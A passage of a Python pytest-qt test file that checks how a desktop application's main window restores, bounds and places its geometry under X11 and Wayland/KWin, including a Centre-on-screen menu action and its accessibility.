            if arg.startswith("string:") and arg.endswith(".js"):
                script = Path(arg[len("string:") :]).read_text()
                found = dict(re.findall(r"(fw|fh) = (\d+) \+", script))
                asked.append((int(found["fw"]), int(found["fh"])))
        return subprocess.CompletedProcess(argv, 0, b"", b"")

    window = geometry_window(
        qtbot,
        built,
        [],
        position=(0, 0),
        size=oversized(),
        place=functools.partial(
            placement.place_window,
            environ={"XDG_SESSION_TYPE": "wayland"},
            which=lambda _name: "/usr/bin/dbus-send",
            run=fake_kwin,
        ),
    )

    assert asked == [(window.width(), window.height())]


def test_a_maximised_window_reopens_maximised_and_is_not_placed(qtbot, built) -> None:
    """Its position is the screen's, so asking for the stored coordinates would
    un-maximise it to honour them."""
    asked: list[Rect] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(300, 400),
        size=(640, 480),
        maximized=True,
        place=wayland_place(asked),
    )

    assert window.isMaximized()
    assert asked == []


def test_a_remembered_size_is_not_shrunk_by_the_default_margin(qtbot, built) -> None:
    """A size the user chose is bounded by the screen, not by SCREEN_FRACTION.

    One constant was serving two jobs (LWSM-1283): a taste judgement about how
    much of the screen to fill on a FIRST run, and ADR-0007's guard against
    restoring a size recorded on a bigger monitor. Applied to a remembered size,
    the taste judgement shrank a window the user had dragged out to fill the
    screen by a tenth on every launch. ADR-0007 asks for "clamped to the
    available area", and the available area is the whole of it.

    Asked with the full available area as the remembered size, because that is
    the case the margin used to cut and any smaller size cannot see the
    difference. Maximising was never affected — it is stored as a flag.
    """
    room = QApplication.primaryScreen().availableGeometry()
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        size=(room.width(), room.height()),
        place=wayland_place([]),
    )

    assert window.width() == room.width(), (
        f"the remembered width {room.width()} came back as {window.width()}; "
        "SCREEN_FRACTION is still being applied to a size the user chose"
    )


def test_the_screen_margin_still_exists_and_is_opt_in(qtbot, built) -> None:
    """The other half, or the change above would read as deleting the margin.

    Both fractions asked of `_bounded_to_screen` directly, against a size larger
    than the screen so the clamp actually bites. The pair is the property and
    neither half holds alone: the default must NOT clamp to SCREEN_FRACTION, and
    SCREEN_FRACTION must still clamp when asked for.

    The WIRING for an unremembered size is
    `test_the_default_size_asks_for_the_screen_margin` below, and it has to
    assert the CALL rather than the window: the content cannot get wider than
    nine tenths of the screen, because `DEFAULT_VISIBLE_ROWS` caps the height at
    eight rows and `NAME_COLUMN_CHARS` caps and elides the widest column. A
    window-level assertion would therefore pass whether or not the fraction were
    passed — the vacuous shape LWSM-1149's geometry tests were rewritten to
    avoid.
    """
    window = geometry_window(qtbot, built, two_rows(), place=wayland_place([]))
    room = QApplication.primaryScreen().availableGeometry()
    huge = QSize(room.width() * 3, room.height() * 3)

    assert window._bounded_to_screen(huge).width() == room.width(), (
        "the default clamp must be the whole available area — that is what "
        "ADR-0007 asks for"
    )
    assert window._bounded_to_screen(
        huge, fraction=mainwindow.SCREEN_FRACTION
    ).width() == int(room.width() * mainwindow.SCREEN_FRACTION), (
        "SCREEN_FRACTION must still clamp when it is asked for, or a first run "
        "opens filled to the edges"
    )


def test_centre_reports_when_no_screen_answers(qtbot, built, monkeypatch) -> None:
    """A user-invoked action that does nothing must not also say nothing.

    `_screen_area` returned `None` and `centre_on_screen` returned silently, so
    the menu entry did nothing with no message anywhere — reachable on a monitor
    hot-unplug, and ADR-0007 forbids the action "being offered and doing
    nothing" in as many words (LWSM-1283).

    Patched on the INSTANCE, which works because `MainWindow` is a Python class
    and `self._screen_area()` finds the instance attribute first. The class-level
    route would not: PySide6 binds Qt virtuals at construction, which is the trap
    CLAUDE.md records for `paintEvent`.
    """
    window = geometry_window(qtbot, built, two_rows(), place=wayland_place([]))
    monkeypatch.setattr(window, "_screen_area", lambda: None)

    window.centre_on_screen()

    assert message_of(window), (
        "Centre on screen found no screen and reported nothing at all"
    )


def test_no_window_handle_waits_rather_than_firing_at_zero(
    qtbot, built, monkeypatch
) -> None:
    """The `handle is None` case took the delay measured to FAIL.

    `if handle is None or handle.isExposed()` merged two opposite cases
    (LWSM-1283). `isExposed()` means the Expose has already been and gone, so
    firing at 0 ms is right. `handle is None` means one is still coming, and 0 ms
    is the delay `showEvent`'s own docstring records as measured-failing against
    real KWin. Now it waits `PLACEMENT_FALLBACK_MS`, the shortest measured to
    work.

    Defensive: a top-level widget has a handle by the time `showEvent` runs, so
    this asserts the value that WOULD be used. The observable is the delay the
    timer is armed with, captured at `QTimer.singleShot`.
    """
    armed: list[int] = []
    controller = build_controller(built, two_rows(), FakeProbe(5005))
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        position=(300, 400),
        size=(640, 480),
        place=wayland_place([]),
    )
    qtbot.addWidget(window)
    monkeypatch.setattr(window, "windowHandle", lambda: None)
    monkeypatch.setattr(
        mainwindow.QTimer,
        "singleShot",
        staticmethod(lambda ms, *_: armed.append(ms)),
    )

    window.show()

    assert armed == [mainwindow.PLACEMENT_FALLBACK_MS], (
        f"with no window handle the placement was armed at {armed} ms; 0 ms is "
        "the delay measured to fail under Wayland"
    )


@pytest.mark.parametrize("deferred", ["size floor", "placement"])
def test_a_deferred_call_dies_with_its_window(
    qtbot, built, monkeypatch, deferred: str
) -> None:
    """A window destroyed before its zero-timer fires is left alone (LWSM-1399).

    `QTimer.singleShot(ms, bound_method)` has no receiver, so Qt cannot cancel
    it when the window goes: the call runs against a deleted layout and raises
    in the event loop. Found by LWSM-1374's shuffled order on CI, where a
    window test's queued `_apply_size_floor` fired inside the NEXT test. In the
    app it is a window torn down with a re-measure or a placement pending.
    pytest-qt fails this test on any exception the event loop catches.
    """
    import types

    import shiboken6

    controller = build_controller(built, two_rows(), FakeProbe(5005))
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        position=(300, 400),
        size=(640, 480),
        place=wayland_place([]),
    )
    if deferred == "size floor":
        window._schedule_size_floor()
    else:
        # A handle already exposed, so `showEvent` queues the placement at
        # 0 ms. Only a ZERO delay outlives its object: PySide6 cancels a
        # non-zero `singleShot` to a deleted object's method and does not
        # cancel a zero one (measured 2026-10-08, PySide6 6.12.0).
        exposed = types.SimpleNamespace(
            isExposed=lambda: True,
            screenChanged=types.SimpleNamespace(connect=lambda _slot: None),
        )
        monkeypatch.setattr(window, "windowHandle", lambda: exposed)
        window.show()

    shiboken6.delete(window)
    qtbot.wait(50)


def test_the_default_size_asks_for_the_screen_margin(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """A size WE choose keeps SCREEN_FRACTION, so a first run is not edge to edge.

    The counterpart to the two remembered-size tests: they assert the margin is
    NOT applied to a size the user chose, and without this one that change reads
    as having deleted the margin outright.

    **Asserts the call, not the window, and that is not a weaker test here — it
    is the only observable.** The content-derived size cannot exceed nine tenths
    of the screen, so the clamp never bites and the window looks identical either
    way. What can be observed is which fraction the default path asks for.

    Driven through the real first-run path — empty registry, shown, rows
    delivered by a rescan — so it is the wiring under test and not the helper.
    """
    asked: list[float] = []
    real = MainWindow._bounded_to_screen

    def spy(self, size, *, fraction=1.0):
        asked.append(fraction)
        return real(self, size, fraction=fraction)

    monkeypatch.setattr(MainWindow, "_bounded_to_screen", spy)
    window, _ = rescan_window(
        qtbot,
        built,
        [],
        tmp_path,
        FakeScanResult(
            projects=(
                FakeDetected(
                    path=tmp_path / "found", name="found", port=FakePortFinding(5005)
                ),
            )
        ),
    )
    with qtbot.waitExposed(window):
        window.show()
    run_rescan(qtbot, window)

    assert mainwindow.SCREEN_FRACTION in asked, (
        f"the default size path asked for {asked}; with nothing remembered it "
        "must keep SCREEN_FRACTION's margin so a first run does not open "
        "filling the screen"
    )


def test_rows_arriving_after_show_do_not_shrink_a_remembered_size(
    qtbot, built, tmp_path
) -> None:
    """The OTHER ordering, which is the one the real app has.

    Two places apply a remembered size and which runs last depends on when rows
    arrive. `__init__` calls `_sync_rows`, so a controller built with records
    reaches `_apply_default_geometry` BEFORE `show()`, and
    `_restore_size_and_state` then wins. In the real app the scan is
    asynchronous, rows land after the window is up, and
    `_apply_default_geometry` is the one that runs last.

    **Both sites need the fix and only this ordering tests the second.** Measured
    while mutating LWSM-1283: passing SCREEN_FRACTION in
    `_apply_default_geometry`'s remembered branch survived the whole suite,
    because every fixture that remembered a size also handed its rows over at
    construction. That is the one-row-fixture trap from CLAUDE.md one level up —
    the fixtures could not reach the ordering, so the ordering was untested.

    A first run with an empty registry, shown, then given rows through the real
    rescan path, which is the sequence
    `test_the_geometry_waits_for_the_rows_a_first_run_has_not_scanned_yet`
    already pins.
    """
    room = QApplication.primaryScreen().availableGeometry()
    window, _ = rescan_window(
        qtbot,
        built,
        [],
        tmp_path,
        FakeScanResult(
            projects=(
                FakeDetected(
                    path=tmp_path / "found", name="found", port=FakePortFinding(5005)
                ),
            )
        ),
        size=(room.width(), room.height()),
    )
    with qtbot.waitExposed(window):
        window.show()
    assert not window._geometry_applied, "nothing to measure with no rows"

    run_rescan(qtbot, window)

    assert window._geometry_applied, "the first rows must set the opening size"
    assert window.width() == room.width(), (
        f"the remembered width {room.width()} came back as {window.width()} "
        "once rows arrived; SCREEN_FRACTION is being applied to a size the user "
        "chose on the path the real app takes"
    )


def test_a_maximised_window_is_maximised_before_any_tick(
    qtbot, built, big_screen
) -> None:
    """Size and maximised state are applied directly, not on the deferred path.

    ADR-0007 divides the work: "Size and maximised state are applied directly
    on every platform — `resize()` is honoured under Wayland; only placement is
    refused", and only the KWin call is deferred. Both rode the deferred path
    until LWSM-1263, so a remembered-maximised window opened at its normal size
    and jumped to maximised a tick later — on X11 too, where nothing needed
    deferring.

    **No `qtbot.wait` and no `waitExposed`, deliberately.** `geometry_window`
    waits for exposure, which is past the tick, so every existing test here
    passes whichever path applies the state and none of them can see this. The
    property is that `show()` alone is enough: `showEvent` is delivered
    synchronously, so the state must be on when it returns.

    Asserts the SIZE as well, because both moved together and a fix that
    reached only the maximised flag would look right. A maximised window keeps
    its normal size underneath so un-maximising gives back the window the user
    had, which is why `normalGeometry` is the thing to read.
    """
    controller = build_controller(built, two_rows(), FakeProbe(5005))
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        position=(300, 400),
        size=(REMEMBERED_WIDTH, 480),
        maximized=True,
        place=wayland_place([]),
    )
    qtbot.addWidget(window)

    window.show()

    assert window.isMaximized(), (
        "the window was not maximised when showEvent returned, so the state is "
        "still being applied on the deferred placement path"
    )
    assert window.normalGeometry().size().toTuple() == (REMEMBERED_WIDTH, 480), (
        f"the normal size is {window.normalGeometry().size().toTuple()}, not "
        "the remembered one, so un-maximising would not give back the "
        "window the user had"
    )


def test_a_maximised_window_arms_no_deferred_placement(qtbot, built) -> None:
    """Nothing to place means nothing to wait for (LWSM-1263).

    `showEvent` returns before installing a filter or arming a timer when the
    window is maximised or has no remembered position. The observable is that
    the compositor is never asked — the same assertion
    `test_a_maximised_window_reopens_maximised_and_is_not_placed` makes after
    exposure, made here before it, so a placement that fires early is caught
    too.
    """
    asked: list[Rect] = []
    controller = build_controller(built, two_rows(), FakeProbe(5005))
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        position=(300, 400),
        size=(640, 480),
        maximized=True,
        place=wayland_place(asked),
    )
    qtbot.addWidget(window)

    window.show()
    qtbot.wait(20)

    assert asked == [], f"a maximised window was placed at {asked}"


def test_a_position_from_an_unplugged_monitor_lands_on_a_screen(qtbot, built) -> None:
    """The clamp, observed on the window rather than on the arithmetic — a
    `place_window` wired up without `clamp_to_screens` would put the window
    where the user could not reach it."""
    room = QApplication.primaryScreen().availableGeometry()
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(room.x() + room.width() + 4000, 0),
        size=(REMEMBERED_WIDTH, 480),
        place=functools.partial(
            placement.place_window, environ={"XDG_SESSION_TYPE": "x11"}
        ),
    )

    assert window.pos().x() + window.width() <= room.x() + room.width()


def test_nothing_remembered_leaves_the_window_where_it_was_put(qtbot, built) -> None:
    """A first run. `_restore_position` must not place a window at (0, 0)
    because that is what an unset coordinate defaults to — which is why
    `Settings` stores `None` rather than `0`."""
    asked: list[Rect] = []
    window = geometry_window(qtbot, built, two_rows(), place=wayland_place(asked))

    assert asked == []
    assert not window.isMaximized()


def test_closing_remembers_the_frame_corner_and_the_client_size(
    qtbot, built, big_screen
) -> None:
    """The round trip, asserted as a round trip: what `closeEvent` stores is
    exactly what `move` and `resize` were given, so a window reopened from it
    lands where it was rather than a decoration's width away."""
    stored: list[tuple[Rect | None, bool, bool]] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        save_geometry=lambda rect, maximized, known: stored.append(
            (rect, maximized, known)
        ),
    )
    window.resize(920, 540)
    window.move(111, 222)
    qtbot.wait(1)

    window.close()

    assert stored == [(Rect(111, 222, 920, 540), False, True)]


def test_closing_a_maximised_window_remembers_the_flag_and_the_normal_size(
    qtbot, built, big_screen
) -> None:
    """`normalGeometry`, never `geometry`: storing a maximised window's own
    geometry gives a window that fills the display next run WITHOUT being
    maximised, which the user cannot undo with the maximise button."""
    stored: list[tuple[Rect | None, bool, bool]] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        save_geometry=lambda rect, maximized, known: stored.append(
            (rect, maximized, known)
        ),
    )
    window.resize(920, 540)
    window.move(111, 222)
    qtbot.wait(1)
    window.showMaximized()
    qtbot.wait(1)

    window.close()

    ((rect, maximized, _known),) = stored
    assert maximized
    assert rect is not None
    assert (rect.width, rect.height) == (920, 540)


def test_a_window_with_no_saver_closes_without_complaint(qtbot, built) -> None:
    """The seam defaults to doing nothing for `save_theme`'s reason: closing is
    something a test does by accident, and it must not write into the
    developer's own settings.json."""
    window = geometry_window(qtbot, built, two_rows())

    window.close()

    assert window._save_geometry is None


def test_a_refused_save_is_logged_rather_than_stopping_the_close(qtbot, built) -> None:
    """A window that will not close because its geometry could not be written
    is worse than a window that forgets where it was."""

    def refuse(_rect: Rect | None, _maximized: bool, _known: bool) -> None:
        raise SettingsError("there is no writable configuration directory")

    window = geometry_window(qtbot, built, two_rows(), save_geometry=refuse)

    assert window.close()


def test_centre_on_screen_puts_the_window_in_the_middle(qtbot, built) -> None:
    """The action, observed as a position rather than as a call. Same code path
    as the restore, with the target computed differently — which is ADR-0007's
    observation and the reason there is one `place_window`."""
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(0, 0),
        size=(640, 480),
        place=functools.partial(
            placement.place_window, environ={"XDG_SESSION_TYPE": "x11"}
        ),
    )
    room = QApplication.primaryScreen().availableGeometry()

    window._centre_action.trigger()
    qtbot.wait(1)

    frame = window.frameGeometry()
    assert abs(frame.center().x() - room.center().x()) <= 2
    assert abs(frame.center().y() - room.center().y()) <= 2


def test_centre_on_screen_is_disabled_and_says_why_where_it_cannot_work(
    qtbot, built, monkeypatch
) -> None:
    """ADR-0007's honest degradation: under a Wayland session with no
    `dbus-send` the compositor owns placement and we cannot ask it, so the
    action explains itself rather than being offered and doing nothing."""
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    monkeypatch.setattr(mainwindow.placement.shutil, "which", lambda _name: None)

    window = geometry_window(qtbot, built, two_rows())

    assert not window._centre_action.isEnabled()
    assert "does not let an application place its own window" in (
        window._centre_action.toolTip()
    )


def test_the_disabled_centre_action_explains_itself_without_a_hover(
    qtbot, built, monkeypatch
) -> None:
    """A tooltip was written and Qt never drew it.

    `QMenu.toolTipsVisible()` is False by default — measured 2026-09-02 — and
    `setToolTipsVisible` appeared nowhere in the tree, so ADR-0007's promise
    that the action "is disabled with a tooltip saying why" was not kept for
    the one population it is for.

    Making the tooltip render is necessary and not sufficient:
    `design-accessibility.md` says nothing important is hover-only, because a
    hover is impossible to discover by keyboard. So the label itself has to
    carry the reason, with the detail left to the tooltip.
    """
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    monkeypatch.setattr(mainwindow.placement.shutil, "which", lambda _name: None)

    window = geometry_window(qtbot, built, two_rows())

    assert window._view_menu.toolTipsVisible(), (
        "the tooltip is set on a menu that never renders one"
    )
    assert "unavailable" in window._centre_action.text(), (
        "the only statement of why is behind a hover"
    )


def test_a_window_with_no_kwin_to_ask_does_not_ask_at_startup(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1484: the build already asked whether KWin is there. A no must
    spare the position restore its own D-Bus wait — on a wedged bus that
    wait is the third three seconds before the window is usable."""
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    monkeypatch.setattr(mainwindow.placement.shutil, "which", lambda _n: "/bin/x")
    monkeypatch.setattr(mainwindow.placement, "kwin_on_bus", lambda **_kw: False)
    calls: list[object] = []

    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        place=lambda target, **_kw: calls.append(target),
    )

    assert not window._centre_action.isEnabled()
    assert calls == [], "the restore asked a KWin the build found absent"


def test_the_kwin_check_gets_only_what_the_contrast_read_left(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1484: the contrast read and the KWin check share one startup
    budget, so a slow first read shortens the second rather than stacking a
    fresh three seconds on it."""
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    monkeypatch.setattr(mainwindow.placement.shutil, "which", lambda _n: "/bin/x")
    given: list[object] = []

    def kwin(**kw):
        given.append(kw.get("timeout"))
        return True

    monkeypatch.setattr(mainwindow.placement, "kwin_on_bus", kwin)

    def slow_contrast() -> bool:
        threading.Event().wait(0.3)
        return False

    geometry_window(
        qtbot,
        built,
        two_rows(),
        theme_id=FOLLOW_SYSTEM,
        read_high_contrast=slow_contrast,
        read_dark=lambda: False,
    )

    assert len(given) == 1
    assert isinstance(given[0], float)
    assert given[0] <= placement.DBUS_TIMEOUT_S - 0.3


def unasked_kwin(monkeypatch, later: bool) -> list[object]:
    """Wayland, `dbus-send` present, and the build's KWin check unasked
    because the startup budget was spent; `later` is the answer once asked
    with time to spare. Returns the timeout of every call."""
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    monkeypatch.setattr(mainwindow.placement.shutil, "which", lambda _n: "/bin/x")
    asked: list[object] = []
    real = mainwindow.placement.kwin_on_bus

    def never(*_args, **_kwargs):
        raise AssertionError("a spent budget asked the bus")

    def kwin(**kw):
        asked.append(kw.get("timeout"))
        # The first answer is the real one for a spent budget.
        return real(never, timeout=0.0) if len(asked) == 1 else later

    monkeypatch.setattr(mainwindow.placement, "kwin_on_bus", kwin)
    return asked


def test_an_unasked_kwin_is_asked_again_and_the_position_restored(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1520: a contrast read that times out at login spends the whole
    startup budget, and the KWin check that follows was read as KWin absent,
    so Centre stayed off and the remembered position was never restored on
    a working KWin session. Not asked is asked again, once, a little later."""
    monkeypatch.setattr(mainwindow, "KWIN_RETRY_MS", 10)
    asked = unasked_kwin(monkeypatch, later=True)
    calls: list[object] = []

    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        place=lambda target, **_kw: calls.append(target) or target,
    )
    assert window._centre_action.isEnabled(), "Centre was disabled unasked"
    qtbot.waitUntil(lambda: len(asked) == 2, timeout=2000)

    assert asked[1] == placement.DBUS_TIMEOUT_S
    qtbot.waitUntil(lambda: bool(calls), timeout=2000)
    assert (calls[0].x, calls[0].y) == (100, 200)
    assert window._centre_action.isEnabled()


def test_a_late_kwin_yes_does_not_move_a_window_the_user_moved(
    qtbot, built, monkeypatch
) -> None:
    """The retry restores the remembered position only for a window nobody has
    moved since the first placement tick. A user who dragged the window in the
    meantime keeps where they put it."""
    monkeypatch.setattr(mainwindow, "KWIN_RETRY_MS", 60_000)
    asked = unasked_kwin(monkeypatch, later=True)
    calls: list[object] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        place=lambda target, **_kw: calls.append(target) or target,
    )
    qtbot.wait(20)  # the first placement tick has run, and skipped: unasked
    window.move(321, 123)
    window._retry_kwin()  # by hand: a timer could fire first on a busy machine

    qtbot.waitUntil(lambda: len(asked) == 2, timeout=3000)
    qtbot.wait(20)

    assert calls == []
    assert window._centre_action.isEnabled()


def test_a_late_kwin_yes_does_not_move_a_window_the_user_has_used(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1616 (review row 15.4). The guard above relied on `moveEvent`,
    and the retry only runs on Wayland, where a program is not told its own
    position, so a drag likely gave no event and the window was pulled back.
    Any click or key press after the placement tick now counts: a skipped
    restore leaves the window where the compositor put it.

    Dies on restoring after the user pressed in the window."""
    monkeypatch.setattr(mainwindow, "KWIN_RETRY_MS", 60_000)
    asked = unasked_kwin(monkeypatch, later=True)
    calls: list[object] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        place=lambda target, **_kw: calls.append(target) or target,
    )
    qtbot.wait(20)
    from PySide6.QtTest import QTest

    QTest.mouseClick(window.windowHandle(), Qt.MouseButton.LeftButton)
    window._retry_kwin()  # by hand: a timer could fire first on a busy machine

    qtbot.waitUntil(lambda: len(asked) == 2, timeout=3000)
    qtbot.wait(20)

    assert calls == []


def test_a_remembered_size_is_bounded_by_the_screen_it_will_be_placed_on(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1616 (review row 15.3). The size was bounded by the screen the
    window first appeared on, normally the primary: a 3000x1800 window saved
    on a 4K second monitor came back laptop-sized, was placed there at that
    size, and was saved smaller for good. ADR-0007 says the CURRENT screens.

    Dies on bounding by the window's first screen."""

    class Big:
        def availableGeometry(self) -> QRect:
            return QRect(1920, 0, 3840, 2160)

    window = geometry_window(qtbot, built, two_rows(), position=(2000, 100))
    window._can_place = True
    window._placement_tick_done = False
    monkeypatch.setattr(
        mainwindow.QApplication,
        "screenAt",
        staticmethod(lambda point: Big() if point.x() >= 1920 else None),
    )

    assert window._bounded_to_screen(QSize(3000, 1800)) == QSize(3000, 1800)
    small = window.screen().availableGeometry()
    window._placement_tick_done = True
    assert window._bounded_to_screen(QSize(3000, 1800)) == small.size(), (
        "once placed, the screen it is on bounds it: the user may have moved it"
    )
    window._placement_tick_done = False
    window._can_place = False
    assert window._bounded_to_screen(QSize(3000, 1800)) == QSize(3000, 1800).boundedTo(
        small.size()
    ), "a window that cannot be placed stays where it is, so its own screen bounds it"


def test_a_late_kwin_yes_does_not_place_a_window_never_shown(
    qtbot, built, monkeypatch
) -> None:
    """Started in the tray, the window has not been shown when the retry
    runs; KWin would be asked to move a window it does not have. The first
    show places it instead (LWSM-1595, review row 15.6)."""
    monkeypatch.setattr(mainwindow, "KWIN_RETRY_MS", 10)
    asked = unasked_kwin(monkeypatch, later=True)
    calls: list[object] = []
    controller = build_controller(built, two_rows(), FakeProbe(5005))
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        position=(100, 200),
        place=lambda target, **_kw: calls.append(target) or target,
    )
    qtbot.addWidget(window)
    window.start_in_tray()

    qtbot.waitUntil(lambda: len(asked) == 2, timeout=2000)
    qtbot.wait(20)
    assert calls == [], "a window never shown was placed"
    assert window._centre_action.isEnabled()

    with qtbot.waitExposed(window):
        window.show()
    qtbot.waitUntil(lambda: bool(calls), timeout=2000)
    assert (calls[0].x, calls[0].y) == (100, 200)


def test_a_late_kwin_yes_does_not_place_a_maximised_window(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1640 (18.5). Placing a maximised window un-maximises it, and only
    the state remembered from the last run was asked about."""
    monkeypatch.setattr(mainwindow, "KWIN_RETRY_MS", 60_000)
    asked = unasked_kwin(monkeypatch, later=True)
    calls: list[object] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        place=lambda target, **_kw: calls.append(target) or target,
    )
    qtbot.wait(20)  # the first placement tick has run, and skipped: unasked
    window.setWindowState(Qt.WindowState.WindowMaximized)
    qtbot.wait(20)
    assert window.isMaximized()
    # A Wayland program is not told it moved, so the retry cannot go by that.
    window._moved_since_placement_tick = False
    window._retry_kwin()  # by hand: a timer could fire first on a busy machine

    qtbot.waitUntil(lambda: len(asked) == 2, timeout=3000)
    qtbot.wait(20)

    assert calls == []


def test_centre_asks_an_unasked_kwin_before_it_moves_anything(
    qtbot, built, monkeypatch
) -> None:
    """The user may reach Centre before the retry runs. It asks then, with
    the full timeout: the wait is one the user started."""
    monkeypatch.setattr(mainwindow, "KWIN_RETRY_MS", 60_000)
    asked = unasked_kwin(monkeypatch, later=True)
    calls: list[object] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        place=lambda target, **kw: calls.append(kw) or target,
    )

    window._centre_action.trigger()

    assert asked[1:] == [placement.DBUS_TIMEOUT_S]
    assert calls and calls[-1].get("centre") is True


def test_a_retry_that_finds_no_kwin_disables_centre(qtbot, built, monkeypatch) -> None:
    """Asked properly and answered no: ADR-0007's case, disabled with its
    reason, and nothing is placed."""
    monkeypatch.setattr(mainwindow, "KWIN_RETRY_MS", 10)
    asked = unasked_kwin(monkeypatch, later=False)
    calls: list[object] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        place=lambda target, **_kw: calls.append(target),
    )
    qtbot.waitUntil(lambda: len(asked) == 2, timeout=2000)
    qtbot.wait(20)

    assert not window._centre_action.isEnabled()
    assert calls == []


def test_centre_on_screen_carries_a_mnemonic_and_is_retranslated(qtbot, built) -> None:
    """`§ O8` clause 2 — every action reachable from the keyboard — and the
    label set in `_retranslate_menus` rather than at construction, so
    LanguageChange has one place to go."""
    window = geometry_window(qtbot, built, two_rows())

    assert window._centre_action.text() == "&Centre on screen"
    window._centre_action.setText("")
    window._view_menu.setTitle("")
    window.changeEvent(QEvent(QEvent.Type.LanguageChange))

    assert window._centre_action.text() == "&Centre on screen"
    assert window._view_menu.title() == "&View"


def test_an_enabled_centre_action_explains_nothing_extra(qtbot, built) -> None:
    """The whole point of the disabled one is that it explains itself, so the
    enabled one must not also carry an explanation.

    Asserted as "the tooltip is the label" and not as "there is no tooltip",
    because there is no such state: `setToolTip("")` leaves a `QAction`
    falling back to its own text, the same way `setAccessibleName("")` leaves
    a widget in the accessibility tree. Writing the assertion the other way
    round would fail against correct code.
    """
    window = geometry_window(qtbot, built, two_rows())

    assert window._centre_action.isEnabled()
    assert window._centre_action.toolTip() == "Centre on screen"


def test_centre_reports_when_the_desktop_refuses(qtbot, built) -> None:
    """`place_window` returning `None` is what the user is told about, rather
    than an action that appears to have worked."""
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        place=lambda *_args, **_kwargs: None,
    )

    window.centre_on_screen()

    assert "would not let the window be moved" in message_of(window)


def test_placement_is_told_the_frame_margins(qtbot, built, monkeypatch) -> None:
    """LWSM-1354. On X11 the frame is what must fit the work area, and only the
    window knows how big its decoration came out. The offscreen platform draws
    none, so the frame is widened here to stand in for a window manager's."""
    calls: list[dict] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        place=lambda *_args, **kwargs: calls.append(kwargs) or None,
    )
    real = window.frameGeometry()
    monkeypatch.setattr(
        window,
        "frameGeometry",
        lambda: QRect(real.x(), real.y(), window.width() + 2, window.height() + 27),
    )

    window.centre_on_screen()

    assert calls[-1]["frame_margins"] == (2, 27)


def test_rows_arriving_after_the_restore_do_not_undo_the_remembered_size(
    qtbot, built, big_screen
) -> None:
    """The ordering in which `_apply_default_geometry` runs LAST, which is the
    only one where its preference for the remembered size decides anything.

    `_sync_rows` runs inside `__init__`, so a window built with records already
    knows about them and sizes itself before it is ever shown — and
    `_restore_size_and_state`, which fires off the first `showEvent`, then has the
    last word whatever `_apply_default_geometry` decided. Built with NOTHING,
    the order reverses: the restore happens first and the measured size lands
    afterwards, on top of the size the user chose.

    Found by a mutation that survived the whole suite on 2026-08-21 — every
    other test here reaches this method through the ordering in which its
    result is immediately overwritten, so the branch ran and could not be
    observed. A first run with an empty or unreadable `projects.json` is the
    live case, and a rescan that finds the user's first project is the other.
    """
    controller = build_controller(built, [], FakeProbe(5005))
    window = MainWindow(
        controller, Theme.default(), [], position=(0, 0), size=(905, 505)
    )
    qtbot.addWidget(window)
    with qtbot.waitExposed(window):
        window.show()
    qtbot.wait(1)
    assert rows_of(window) == [], "the restore must happen before any row exists"

    controller.set_records(two_rows())
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    qtbot.wait(1)

    assert len(rows_of(window)) == 2, "the rows must arrive AFTER the restore"
    assert (window.width(), window.height()) == (905, 505)


def test_rows_arriving_after_the_restore_still_bound_an_oversized_size(
    qtbot, built
) -> None:
    """The same reversed ordering, with a size no screen can hold.

    The test above pins that `_apply_default_geometry` prefers the remembered
    size when it runs last; this pins that preferring it is not the same as
    applying it whole. Dropping the bound there survived the whole suite on
    2026-08-25 — every other oversized test reaches the method through the
    ordering in which its result is overwritten by the restore, so the bound
    ran and could not be observed. Same shape as the mutation that produced the
    test above, one property along.
    """
    room = QApplication.primaryScreen().availableGeometry()
    controller = build_controller(built, [], FakeProbe(5005))
    window = MainWindow(
        controller, Theme.default(), [], position=(0, 0), size=oversized()
    )
    qtbot.addWidget(window)
    with qtbot.waitExposed(window):
        window.show()
    qtbot.wait(1)

    controller.set_records(two_rows())
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    qtbot.wait(1)

    assert len(rows_of(window)) == 2, "the rows must arrive AFTER the restore"
    assert window.width() <= room.width()
    assert window.height() <= room.height()


def test_a_wayland_session_stores_the_size_and_leaves_the_position_alone(
    qtbot, built, monkeypatch, big_screen
) -> None:
    """The finding that shaped the whole item, asserted at the seam.

    Under Wayland a client is never told where it is, so Qt answers 0,0 —
    which is a real position, not an error, and would be written as though the
    user had put the window in the corner. Measured against real KWin on
    2026-08-21: the compositor reported this app's window at 640,480 while Qt
    reported 0,0, and 0,0 is what reached `settings.json`.

    Asserted as the FLAG rather than as the absence of coordinates, because
    the window cannot know what is already stored — leaving the existing
    position untouched is `build_window`'s half, and it has its own test. The
